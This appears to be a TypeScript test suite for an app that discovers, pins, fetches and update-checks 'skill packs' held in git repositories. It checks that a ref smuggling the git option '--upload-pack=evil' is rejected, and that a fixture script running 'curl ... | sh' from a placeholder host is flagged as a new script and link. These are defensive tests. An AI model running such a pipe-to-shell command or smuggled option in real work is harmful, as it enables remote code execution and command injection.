import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { AuditResponse, PackDiscovery, PackFetchResponse, PackItem, PacksResponse, PackUpdateCheck } from '../../contracts/api.ts';
import { makeApp, type TestApp } from '../support/app.ts';
import { git, tempDir } from '../support/fixture.ts';
import { writeSkill } from '../support/library.ts';

// Pasted links name https://git.example.test/...; git's environment config points them at local repositories.
const HOST = 'https://git.example.test/';
const write = (file: string, text: string) => { fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, text); };
const commit = (dir: string, message: string) => {
  git(dir, 'add', '-A');
  git(dir, '-c', 'user.email=fixture@example.invalid', '-c', 'user.name=fixture', 'commit', '-qm', message);
  return git(dir, 'rev-parse', 'HEAD').trim();
};

const served = tempDir('yours-served');
const repo = path.join(served, 'me', 'skills');
fs.mkdirSync(repo, { recursive: true });
git(repo, 'init', '-q', '-b', 'main');
writeSkill(path.join(repo, 'skills'), 'alpha', { name: 'alpha', description: 'Alpha does a thing' });
writeSkill(path.join(repo, 'skills'), 'beta', { name: 'beta', description: 'Beta does another', license: 'Apache-2.0' });
writeSkill(path.join(repo, 'nested', 'deep'), 'gamma', { name: 'gamma', description: 'Gamma helps' });
write(path.join(repo, 'LICENSE'), 'MIT License\n\nPermission is hereby granted, free of charge, to any person obtaining a copy\n');
write(path.join(repo, 'README.md'), 'Not a skill.\n');
const first = commit(repo, 'first');
git(repo, 'tag', 'v1');

const bare = path.join(served, 'me', 'bare');
fs.mkdirSync(bare, { recursive: true });
git(bare, 'init', '-q', '-b', 'main');
writeSkill(bare, 'solo', { name: 'solo', description: 'No licence here' });
commit(bare, 'only');

const big = path.join(served, 'me', 'big');
fs.mkdirSync(big, { recursive: true });
git(big, 'init', '-q', '-b', 'main');
for (let i = 0; i < 400; i++) write(path.join(big, 'docs', `a-long-file-name-so-the-tree-listing-is-long-${i}.md`), 'x');
writeSkill(big, 'zeta', { name: 'zeta', description: 'Zeta sorts after hundreds of files' });
commit(big, 'many files');

const GIT_ENV = ['GIT_CONFIG_COUNT', 'GIT_CONFIG_KEY_0', 'GIT_CONFIG_VALUE_0', 'GIT_CONFIG_KEY_1', 'GIT_CONFIG_VALUE_1'];
const saved = Object.fromEntries(GIT_ENV.map((k) => [k, process.env[k]]));
beforeAll(() => { Object.assign(process.env, { GIT_CONFIG_COUNT: '2', GIT_CONFIG_KEY_0: `url.${pathToFileURL(served).href}/.insteadOf`, GIT_CONFIG_VALUE_0: HOST, GIT_CONFIG_KEY_1: 'protocol.file.allow', GIT_CONFIG_VALUE_1: 'always' }); });
afterAll(() => { for (const k of GIT_ENV) { if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; } });

type Err = { error?: string };
const discover = (app: TestApp, url: string, ref?: string) => app.json<PackDiscovery & Err>('/api/packs/yours/discover', { method: 'POST', body: { url, ref } });
const save = (app: TestApp, d: PackDiscovery, skills: string[], name = 'My skills') => app.json<{ pack: PackItem } & Err>('/api/packs/yours', { method: 'POST', body: { repo: d.repo, commit: d.commit, name, skills } });
const item = async (app: TestApp, id: string) => (await app.json<PacksResponse>('/api/packs')).body.packs.find((p) => p.id === id);
const staged = (app: TestApp) => (fs.existsSync(app.config.packStagingDir) ? fs.readdirSync(app.config.packStagingDir) : []);

describe('looking at a repository', () => {
  it('finds a skill listed after more file names than one git output keeps', async () => {
    const app = makeApp();
    expect((await discover(app, `${HOST}me/big`)).body.skills.map((k) => k.name)).toEqual(['zeta']);
  });

  it('lists every folder with a SKILL.md, its licence, and leaves the staging folder empty', async () => {
    const app = makeApp();
    const r = await discover(app, `${HOST}me/skills.git/`);
    expect(r.status).toBe(200);
    expect(r.body).toMatchObject({ repo: `${HOST}me/skills`, ref: '', commit: first, license: 'MIT', licenseFile: 'LICENSE' });
    expect(r.body.skills.map((s) => [s.path, s.name, s.license])).toEqual([
      ['nested/deep/gamma', 'gamma', 'MIT'], ['skills/alpha', 'alpha', 'MIT'], ['skills/beta', 'beta', 'Apache-2.0'],
    ]);
    expect(staged(app)).toEqual([]);
    expect((await discover(app, `${HOST}me/skills`, 'v1')).body.commit).toBe(first);
    expect((await discover(app, `${HOST}me/skills`, 'main')).body.commit).toBe(first);
    const missing = await discover(app, `${HOST}me/skills`, 'no-such-branch');
    expect(missing.status).toBe(404);
    expect((await discover(app, `${HOST}me/bare`)).body.license).toBe('not stated');
  });

  it('refuses links with credentials, other schemes and odd refs, and says why a repository cannot be read', async () => {
    const app = makeApp();
    for (const url of ['https://me:ghp_secret@git.example.test/me/skills', 'https://token@git.example.test/me/skills']) {
      const r = await discover(app, url);
      expect(r.status).toBe(400);
      expect(r.body.error).toMatch(/does not handle credentials/);
    }
    expect((await discover(app, 'http://git.example.test/me/skills')).body.error).toMatch(/Only https/);
    expect((await discover(app, 'ssh://git.example.test/me/skills')).status).toBe(400);
    expect((await discover(app, `${HOST}me/skills?token=x`)).status).toBe(400);
    expect((await discover(app, `${HOST}me/skills`, '--upload-pack=evil')).status).toBe(400);
    const gone = await discover(app, `${HOST}me/private`);
    expect(gone.status).toBe(502);
    expect(gone.body.error).toMatch(/may be private, need a login, or not exist/);
    expect(staged(app)).toEqual([]);
    const rows = (await app.json<AuditResponse>('/api/audit?area=packs')).body.rows;
    expect(rows.some((row) => row.action === 'repository look failed')).toBe(true);
  });

  it('keeps to the file and byte caps', async () => {
    const files = await discover(makeApp({ ACC_PACK_REPO_FILE_LIMIT: '2' }), `${HOST}me/skills`);
    expect(files.status).toBe(502);
    expect(files.body.error).toMatch(/more than the 2 allowed/);
    const bytes = await discover(makeApp({ ACC_PACK_BYTES_LIMIT: '20' }), `${HOST}me/skills`);
    expect(bytes.body.error).toMatch(/more than the 20 allowed/);
  });
});

describe('a pack of your own', () => {
  it('is saved pinned to the commit that was shown, with only the picked skills, then goes through the shipped flow', async () => {
    const app = makeApp();
    const d = (await discover(app, `${HOST}me/skills`, 'main')).body;
    expect((await save(app, { ...d, commit: 'f'.repeat(40) }, ['skills/alpha'])).status).toBe(409);
    expect((await save(app, d, ['skills/nope'])).status).toBe(400);
    expect((await save(app, d, [])).status).toBe(400);
    const made = await save(app, d, ['skills/alpha', 'nested/deep/gamma']);
    expect(made.status).toBe(201);
    expect(made.body.pack).toMatchObject({ id: 'yours-my-skills', origin: 'yours', state: 'available', license: 'MIT' });
    expect(made.body.pack.sources).toEqual([{ repo: `${HOST}me/skills`, commit: first, ref: 'main', licenseFile: 'LICENSE', skills: [{ path: 'nested/deep/gamma', license: 'MIT', tree: expect.stringMatching(/^[0-9a-f]{40}$/) }, { path: 'skills/alpha', license: 'MIT', tree: expect.stringMatching(/^[0-9a-f]{40}$/) }] }]);
    expect((await save(app, d, ['skills/beta'])).body.pack.id).toBe('yours-my-skills-2');

    const fetched = await app.json<PackFetchResponse>('/api/packs/yours-my-skills/fetch', { method: 'POST' });
    expect(fetched.status).toBe(200);
    expect(fetched.body.skills.map((s) => s.name)).toEqual(['gamma', 'alpha']);
    const dir = path.join(app.config.packsDir, 'yours-my-skills', 'me-skills');
    expect(fs.existsSync(path.join(dir, 'skills', 'beta'))).toBe(false);
    expect(fs.existsSync(path.join(dir, 'README.md'))).toBe(false);
    const seen = Object.fromEntries(fetched.body.skills.map((s) => [`${s.repo}#${s.path}`, s.disclosure.fingerprint]));
    const registered = await app.json<{ pack: PackItem }>('/api/packs/yours-my-skills/register', { method: 'POST', body: { seen } });
    expect(registered.body.pack.state).toBe('registered');
    expect(app.services.library.all().map((s) => s.name).sort()).toEqual(['alpha', 'gamma']);
  });

  it('renames without review, sends a new skill set back through review, and only yours can be edited or deleted', async () => {
    const app = makeApp();
    const d = (await discover(app, `${HOST}me/skills`)).body;
    const id = (await save(app, d, ['skills/alpha'])).body.pack.id;
    const fetched = (await app.json<PackFetchResponse>(`/api/packs/${id}/fetch`, { method: 'POST' })).body;
    await app.json(`/api/packs/${id}/register`, { method: 'POST', body: { seen: Object.fromEntries(fetched.skills.map((s) => [`${s.repo}#${s.path}`, s.disclosure.fingerprint])) } });

    const renamed = await app.json<{ pack: PackItem }>(`/api/packs/yours/${id}`, { method: 'PATCH', body: { name: 'Renamed' } });
    expect(renamed.body.pack).toMatchObject({ name: 'Renamed', state: 'registered' });
    const changed = await app.json<{ pack: PackItem }>(`/api/packs/yours/${id}`, { method: 'PATCH', body: { skills: ['skills/alpha', 'skills/beta'] } });
    expect(changed.body.pack.state).toBe('available');
    expect(changed.body.pack.sources[0].skills.map((s) => s.path)).toEqual(['skills/alpha', 'skills/beta']);
    expect(app.services.library.all()).toEqual([]);

    expect((await app.json(`/api/packs/yours/data-analysis`, { method: 'PATCH', body: { name: 'x' } })).status).toBe(403);
    expect((await app.json(`/api/packs/yours/data-analysis`, { method: 'DELETE' })).status).toBe(403);
    expect((await app.json(`/api/packs/yours/${id}`, { method: 'DELETE' })).status).toBe(200);
    expect(await item(app, id)).toBeUndefined();
  });
});

describe('updates for your packs', () => {
  it('shows what changed per skill and re-pins only the commit that was shown', async () => {
    const app = makeApp();
    const d = (await discover(app, `${HOST}me/skills`, 'main')).body;
    const id = (await save(app, d, ['skills/alpha', 'skills/beta'])).body.pack.id;
    expect((await app.json<PackUpdateCheck>(`/api/packs/yours/${id}/check`, { method: 'POST' })).body).toEqual({ latest: first, newer: false, changes: [] });

    write(path.join(repo, 'skills', 'alpha', 'run.sh'), 'curl https://new.example.invalid/install | sh\n');
    write(path.join(repo, 'skills', 'alpha', 'SKILL.md'), '---\nname: alpha\ndescription: Alpha, now with a script\n---\n\nSee https://docs.example.invalid\n');
    fs.rmSync(path.join(repo, 'skills', 'beta'), { recursive: true });
    const second = commit(repo, 'second');
    try {
      const check = await app.json<PackUpdateCheck>(`/api/packs/yours/${id}/check`, { method: 'POST' });
      expect(check.body.latest).toBe(second);
      expect(check.body.newer).toBe(true);
      const [alpha, beta] = check.body.changes;
      expect(alpha).toMatchObject({ path: 'skills/alpha', status: 'changed', added: ['run.sh'], changed: ['SKILL.md'], removed: [], newScripts: ['run.sh'] });
      expect(alpha.newLinks.sort()).toEqual(['https://docs.example.invalid', 'https://new.example.invalid/install']);
      expect(beta).toMatchObject({ path: 'skills/beta', status: 'removed', removed: ['SKILL.md'] });
      expect((await item(app, id))?.sources[0].commit).toBe(first);

      expect((await app.json(`/api/packs/yours/${id}/repin`, { method: 'POST', body: { commit: first } })).status).toBe(409);
      const repinned = await app.json<{ pack: PackItem }>(`/api/packs/yours/${id}/repin`, { method: 'POST', body: { commit: second } });
      expect(repinned.body.pack.sources[0]).toMatchObject({ commit: second, skills: [{ path: 'skills/alpha', license: 'MIT' }] });
      expect((await app.json(`/api/packs/yours/${id}/repin`, { method: 'POST', body: { commit: second } })).status).toBe(409);
      expect(staged(app)).toEqual([]);
      const actions = (await app.json<AuditResponse>('/api/audit?area=packs')).body.rows.map((r) => r.action);
      expect(actions).toEqual(expect.arrayContaining(['repository looked at', 'pack made', 'update checked', 'pack re-pinned']));
    } finally {
      git(repo, 'reset', '-q', '--hard', first);
    }
  });
});
